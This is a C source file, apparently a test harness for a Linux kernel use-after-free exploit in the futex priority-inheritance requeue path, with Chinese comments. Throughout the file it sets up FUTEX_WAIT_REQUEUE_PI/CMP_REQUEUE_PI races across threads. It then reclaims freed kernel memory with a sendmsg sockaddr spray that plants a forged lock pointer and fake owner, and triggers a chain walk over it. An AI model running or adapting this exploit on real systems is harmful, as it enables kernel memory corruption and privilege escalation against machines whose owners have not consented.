/* uaf10_test.c — sendmsg 伪造 W->lock 后纯用户态空转，立即由 main 触发链 walk */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/uio.h>
#include <linux/futex.h>
#include <time.h>

static volatile uint32_t *f_target,*f_wait,*f_chain,*f_hold;
static volatile int waiter_ready, owner_started, waiter_waiting, forge_now, fired;
static int sv[2];
static void *fake_lock;
#define FAKE_OWNER 0x1000UL

static long fop(volatile uint32_t *u,int op,uint32_t val,void*to,void*u2,uint32_t v3){
  return syscall(SYS_futex,u,op,val,to,u2,v3);
}

static void *waiter_thread(void *x){
  (void)x;
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  waiter_ready=1;
  while(!owner_started) usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); ts.tv_sec+=1;
  waiter_waiting=1;
  long w=fop(f_wait,FUTEX_WAIT_REQUEUE_PI,0,&ts,(void*)f_target,0);
  printf("W: waiter wait ret=%ld errno=%d tid=%d\n",w,errno,gettid());
  long lh=fop(f_hold,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("W: holds f_hold ret=%ld\n",lh);
  while(!forge_now){ for(volatile int i=0;i<20000;i++); }
  struct sockaddr_un sa; memset(&sa,0,sizeof sa); sa.sun_family=AF_UNIX;
  unsigned char *raw=(unsigned char*)&sa;
  *(uint64_t*)(raw+0x08)=0UL;
  *(uint64_t*)(raw+0x10)=(uint64_t)(uintptr_t)fake_lock;
  struct iovec iov; char b[8]="x"; iov.iov_base=b; iov.iov_len=1;
  struct msghdr m; memset(&m,0,sizeof m);
  m.msg_name=&sa; m.msg_namelen=sizeof sa; m.msg_iov=&iov; m.msg_iovlen=1;
  sendmsg(sv[0],&m,MSG_DONTWAIT);
  fired=1;
  /* 纯用户态空转，绝不进入内核 */
  for(;;){ for(volatile int i=0;i<20000;i++); if(fired>1) break; }
  return NULL;
}

static void *owner_thread(void *x){
  (void)x;
  fop(f_target,FUTEX_LOCK_PI,0,NULL,NULL,0);
  while(!waiter_ready) usleep(1000);
  owner_started=1;
  long lch=fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("O: lock chain ret=%ld\n",lch);
  return NULL;
}

static void *contender(void *x){
  (void)x;
  printf("C: locking f_hold...\n"); fflush(stdout);
  long l=fop(f_hold,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("C: ret=%ld errno=%d\n",l,errno);
  return NULL;
}

int main(void){
  if(socketpair(AF_UNIX,SOCK_DGRAM,0,sv)) return 1;
  fake_lock=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS,-1,0);
  *(uint64_t*)((char*)fake_lock+0x18)=FAKE_OWNER;
  printf("fake_lock=%p owner=0x%lx\n", fake_lock,(unsigned long)FAKE_OWNER); fflush(stdout);
  f_target=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_wait  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_chain =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_hold  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_target=0;*f_wait=0;*f_chain=0;*f_hold=0;
  pthread_t tw,to,tc;
  pthread_create(&tw,NULL,waiter_thread,NULL);
  pthread_create(&to,NULL,owner_thread,NULL);
  while(!waiter_waiting||!owner_started) usleep(1000);
  usleep(100000);
  long r=fop(f_wait,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_target,0);
  printf("REQUEUE ret=%ld errno=%d\n",r,errno); fflush(stdout);
  sleep(2);
  forge_now=1;
  for(volatile int i=0;i<500000;i++);
  while(!fired){ for(volatile int i=0;i<10000;i++); }
  pthread_create(&tc,NULL,contender,NULL);
  sleep(3);
  printf("done\n");
  return 0;
}
